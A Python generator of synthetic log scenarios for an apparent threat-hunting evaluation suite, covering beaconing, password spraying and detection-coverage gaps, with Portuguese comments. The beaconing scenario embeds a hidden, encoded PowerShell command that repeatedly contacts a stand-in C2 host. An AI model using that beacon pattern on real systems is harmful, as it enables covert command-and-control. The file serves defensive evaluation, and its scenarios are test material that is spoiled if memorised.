"""Geradores dos cenários pequenos da suíte (ADR 0021 §2): cada um isola uma capacidade.

- `beaconing-01` (C3/C5): um beacon raro entre oito estações, com um atualizador periódico em todas (near-miss) e
  três IOCs no boletim, um deles ausente.
- `spray-01` (C1): spray no Entra de um IP externo, sem sucesso; um usuário que erra a senha cinco vezes do NAT
  corporativo e entra (near-miss benigno). Negativa só com sonda.
- `cobertura-01` (C12): hunt de LOLBin (certutil baixando arquivo) em seis Windows sem nenhum caso real; dois hosts
  sem Sysmon e um com buraco de 30 h. A resposta certa é a negativa só no subescopo verificado, com as lacunas.

Mesmo contrato do `intrusao-bancaria-01`: `random.Random(semente)`, JSONL canônico, MANIFESTO com sha256, nada de
rótulo nos registros.
"""
import hashlib
import json
import random
from datetime import timedelta
from pathlib import Path

import sintetico as S

WIN = "C:\\Windows\\System32\\"
PS = WIN + "WindowsPowerShell\\v1.0\\powershell.exe"
EXPLORER = "C:\\Windows\\explorer.exe"
CHROME = "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"
AVUPD = "C:\\Program Files\\AntivirusCorp\\avupdate.exe"


def _proxy(out, ts, ip, usuario, metodo, host, uri, status, env, rec):
    local = ts + timedelta(hours=-3)
    out.add("proxy.jsonl", ts, {"time": local.strftime("%Y-%m-%d %H:%M:%S"), "c-ip": ip, "cs-username": usuario,
                                "cs-method": metodo, "cs-host": host, "cs-uri": uri, "sc-status": status,
                                "cs-bytes": env, "sc-bytes": rec, "cs(User-Agent)": "Mozilla/5.0 (Windows NT 10.0)",
                                "s-action": "TCP_TUNNEL" if metodo == "CONNECT" else "TCP_MISS"})


def _dns(out, rng, ts, ip, nome, resp):
    out.add("zeek-dns.jsonl", ts, {"ts": round(ts.timestamp() + rng.random() / 1000, 6), "uid": S.zeek_uid(rng),
                                   "id.orig_h": ip, "id.orig_p": rng.randrange(49152, 65535), "id.resp_h": "192.0.2.53",
                                   "id.resp_p": 53, "proto": "udp", "query": nome, "qtype_name": "A", "rcode_name":
                                   "NOERROR", "answers": [resp], "TTLs": [300.0]})


def _escrever(out, destino, cenario, semente, ambiente):
    destino = Path(destino)
    man = out.escrever(destino)
    amb = destino / "ambiente"
    amb.mkdir(parents=True, exist_ok=True)
    for nome, texto in ambiente.items():
        (amb / nome).write_text(texto, encoding="utf-8")
        man[f"ambiente/{nome}"] = {"sha256": hashlib.sha256(texto.encode()).hexdigest()}
    total = sum(v.get("registros", 0) for v in man.values())
    (destino / "MANIFESTO.json").write_text(json.dumps({"cenario": cenario, "semente": semente, "eventos": total,
                                                        "arquivos": man}, indent=1, sort_keys=True) + "\n",
                                            encoding="utf-8")
    return total


# ------------------------------------------------------------------ beaconing-01
def beaconing(semente, destino):
    rng = random.Random(semente)
    out, w = S.Saida(), None
    w = S.Windows(out, rng)
    ini = S.t0("2026-11-09T00:00:00Z")
    hosts = [(f"ws-ag-{i:02d}", f"192.0.2.{60 + i}", f"usuario{i:02d}") for i in range(1, 9)]
    for h, ip, u in hosts:
        lid = S.logon_id(rng)
        ex = S.guid(rng)
        w.proc(ini + timedelta(hours=8, minutes=rng.randrange(30)), h, f"BEX\\{u}", EXPLORER, EXPLORER, ex, 4000,
               S.guid(rng), WIN + "userinit.exe", lid)
        av = S.guid(rng)
        w.proc(ini + timedelta(minutes=rng.randrange(5)), h, "NT AUTHORITY\\SYSTEM", AVUPD, f'"{AVUPD}" /servico', av,
               2100, S.guid(rng), WIN + "services.exe", "0x3e7")
        # atualizador do antivírus: a cada 30 min em todas as estações (periódico, prevalente, benigno)
        t = ini + timedelta(minutes=rng.randrange(30))
        while t < ini + timedelta(days=2):
            w.conexao(t, h, "NT AUTHORITY\\SYSTEM", AVUPD, av, 2100, ip, "203.0.113.90", 443)
            _proxy(out, t, ip, "-", "CONNECT", "update.antivirus-corp.example", "update.antivirus-corp.example:443",
                   200, 900, 4200)
            t += timedelta(seconds=1800 + rng.randrange(-20, 21))
        # navegação
        for d in range(2):
            for _ in range(rng.randrange(25, 40)):
                ts = ini + timedelta(days=d, hours=11 + rng.randrange(9), minutes=rng.randrange(60),
                                     seconds=rng.randrange(60))
                site, dst = rng.choice([("noticias-economia.example", "203.0.113.60"), ("b3-cotacoes.example",
                                        "203.0.113.63"), ("portal.banco-exemplo.example", "192.0.2.200")])
                _dns(out, rng, ts - timedelta(seconds=1), ip, site, dst)
                w.conexao(ts, h, f"BEX\\{u}", CHROME, S.guid(rng), 7000 + rng.randrange(999), ip, dst, 443)
                _proxy(out, ts, ip, u, "CONNECT", site, f"{site}:443", 200, rng.randrange(800, 3000),
                       rng.randrange(20000, 400000))
    # o beacon: ws-ag-03, PowerShell, a cada ~600 s por 30 h
    h, ip, u = hosts[2]
    ps = S.guid(rng)
    t = S.t0("2026-11-09T14:12:00Z")
    w.proc(t - timedelta(seconds=40), h, f"BEX\\{u}", PS, f"{PS} -NoP -W Hidden -enc " +
           S.ps_enc("while(1){iwr https://sync-telemetria.example/c -UseBasicParsing;sleep 600}"), ps, 6120,
           S.guid(rng), EXPLORER, "0x5a1b2c")
    n = 0
    while t < S.t0("2026-11-10T20:00:00Z"):
        if n % 12 == 0:
            _dns(out, rng, t - timedelta(seconds=1), ip, "sync-telemetria.example", "198.51.100.66")
        w.conexao(t, h, f"BEX\\{u}", PS, ps, 6120, ip, "198.51.100.66", 443)
        _proxy(out, t, ip, u, "CONNECT", "sync-telemetria.example", "sync-telemetria.example:443", 200,
               rng.randrange(300, 700), rng.randrange(200, 900))
        t += timedelta(seconds=600 + rng.randrange(-25, 26))
        n += 1
    inv = ("# Inventário fictício (recorte)\n"
           f"estacoes: [{', '.join(h for h, _, _ in hosts)}]\n"
           f"ips_estacoes: [{', '.join(ip for _, ip, _ in hosts)}]\n")
    return _escrever(out, destino, "beaconing-01", semente, {"inventario.yaml": inv})


# ------------------------------------------------------------------ spray-01
def spray(semente, destino):
    rng = random.Random(semente)
    out = S.Saida()
    ini = S.t0("2026-11-09T00:00:00Z")
    contas = [f"usuario{i:02d}" for i in range(1, 26)]

    def entra(ts, upn, ip, codigo, motivo="Other", pais="BR", ua="Mozilla/5.0 (Windows NT 10.0) Edge/130"):
        out.add("entra-signin.jsonl", ts, {
            "id": "%032x" % rng.getrandbits(128), "createdDateTime": S.iso(ts, ms=False),
            "userPrincipalName": f"{upn}@{S.DOMINIO}", "userDisplayName": upn.title(), "appDisplayName":
            "Office 365 Exchange Online", "ipAddress": ip, "clientAppUsed": "Browser", "userAgent": ua,
            "correlationId": "%032x" % rng.getrandbits(128), "isInteractive": True,
            "status": {"errorCode": codigo, "failureReason": motivo},
            "location": {"city": "Sao Paulo" if pais == "BR" else "Amsterdam", "countryOrRegion": pais},
            "deviceDetail": {"displayName": "", "operatingSystem": ""},
            "conditionalAccessStatus": "success" if codigo == 0 else "notApplied"})
    for d in range(2):
        for c in contas:
            for _ in range(rng.randrange(2, 4)):
                entra(ini + timedelta(days=d, hours=rng.randrange(24), minutes=rng.randrange(60),
                                      seconds=rng.randrange(60)), c, "203.0.113.10", 0)
    for h in range(0, 48, 2):  # conta de sincronização: sign-in não interativo a cada 2 h, a janela toda
        entra(ini + timedelta(hours=h, minutes=1), "svc-sync", "192.0.2.15", 0)
    # near-miss: usuario07 erra a senha 5 vezes do NAT corporativo e entra
    t = S.t0("2026-11-09T12:30:00Z")
    for k in range(5):
        entra(t + timedelta(seconds=20 * k), "usuario07", "203.0.113.10", 50126, "Invalid username or password")
    entra(t + timedelta(seconds=130), "usuario07", "203.0.113.10", 0)
    # o spray: 203.0.113.77, 20 contas, 50126, python-requests, sem sucesso
    t = S.t0("2026-11-10T04:10:00Z")
    for i, c in enumerate(contas[:20]):
        entra(t + timedelta(seconds=37 * i + rng.randrange(5)), c, "203.0.113.77", 50126,
              "Invalid username or password", pais="NL", ua="python-requests/2.31")
    inv = "# Inventário fictício (recorte)\n" + \
          f"contas_entra: [{', '.join(contas + ['svc-sync'])}]\n"
    return _escrever(out, destino, "spray-01", semente, {"inventario.yaml": inv})


# ------------------------------------------------------------------ cobertura-01
def cobertura(semente, destino):
    rng = random.Random(semente)
    out = S.Saida()
    w = S.Windows(out, rng)
    ini = S.t0("2026-11-09T00:00:00Z")
    com_sysmon = ["srv-a01", "srv-a02", "srv-a03", "srv-a04"]
    sem_sysmon = ["srv-b01", "srv-b02"]
    buraco = ("srv-a03", S.t0("2026-11-10T06:00:00Z"), S.t0("2026-11-11T12:00:00Z"))
    for h in com_sysmon + sem_sysmon:
        t = ini + timedelta(minutes=rng.randrange(20))
        while t < ini + timedelta(days=3):
            if h == buraco[0] and buraco[1] <= t < buraco[2]:
                t += timedelta(minutes=50)
                continue
            if h in com_sysmon:
                img, linha = rng.choice([(WIN + "svchost.exe", "svchost.exe -k netsvcs"),
                                         (WIN + "taskhostw.exe", "taskhostw.exe"), (PS, f"{PS} -File C:\\ops\\coleta.ps1"),
                                         (WIN + "cmd.exe", "cmd.exe /c C:\\ops\\rotina.bat")])
                w.proc(t, h, "NT AUTHORITY\\SYSTEM", img, linha, S.guid(rng), rng.randrange(1000, 9000), S.guid(rng),
                       WIN + "services.exe", "0x3e7")
            w.logon(t + timedelta(seconds=3), h, "svc-monitor", 3, S.logon_id(rng), ip="192.0.2.40", pacote="NTLM")
            t += timedelta(minutes=40 + rng.randrange(20))
    inv = "# Inventário fictício (recorte)\n" + f"windows: [{', '.join(com_sysmon + sem_sysmon)}]\n"
    return _escrever(out, destino, "cobertura-01", semente, {"inventario.yaml": inv})


GERADORES = {"beaconing-01": (beaconing, 911), "spray-01": (spray, 1009), "cobertura-01": (cobertura, 1213)}


def main(cenario, argv=None):
    import argparse
    fn, padrao = GERADORES[cenario]
    aqui = Path(__file__).resolve().parent / cenario
    p = argparse.ArgumentParser(description=f"Gera o cenário {cenario} (ver evals/cenarios/pequenos.py).")
    p.add_argument("--semente", type=int, default=padrao)
    p.add_argument("--destino", default=str(aqui / "dados"))
    a = p.parse_args(argv)
    n = fn(a.semente, a.destino)
    print(f"{n} eventos -> {a.destino}")
    return 0
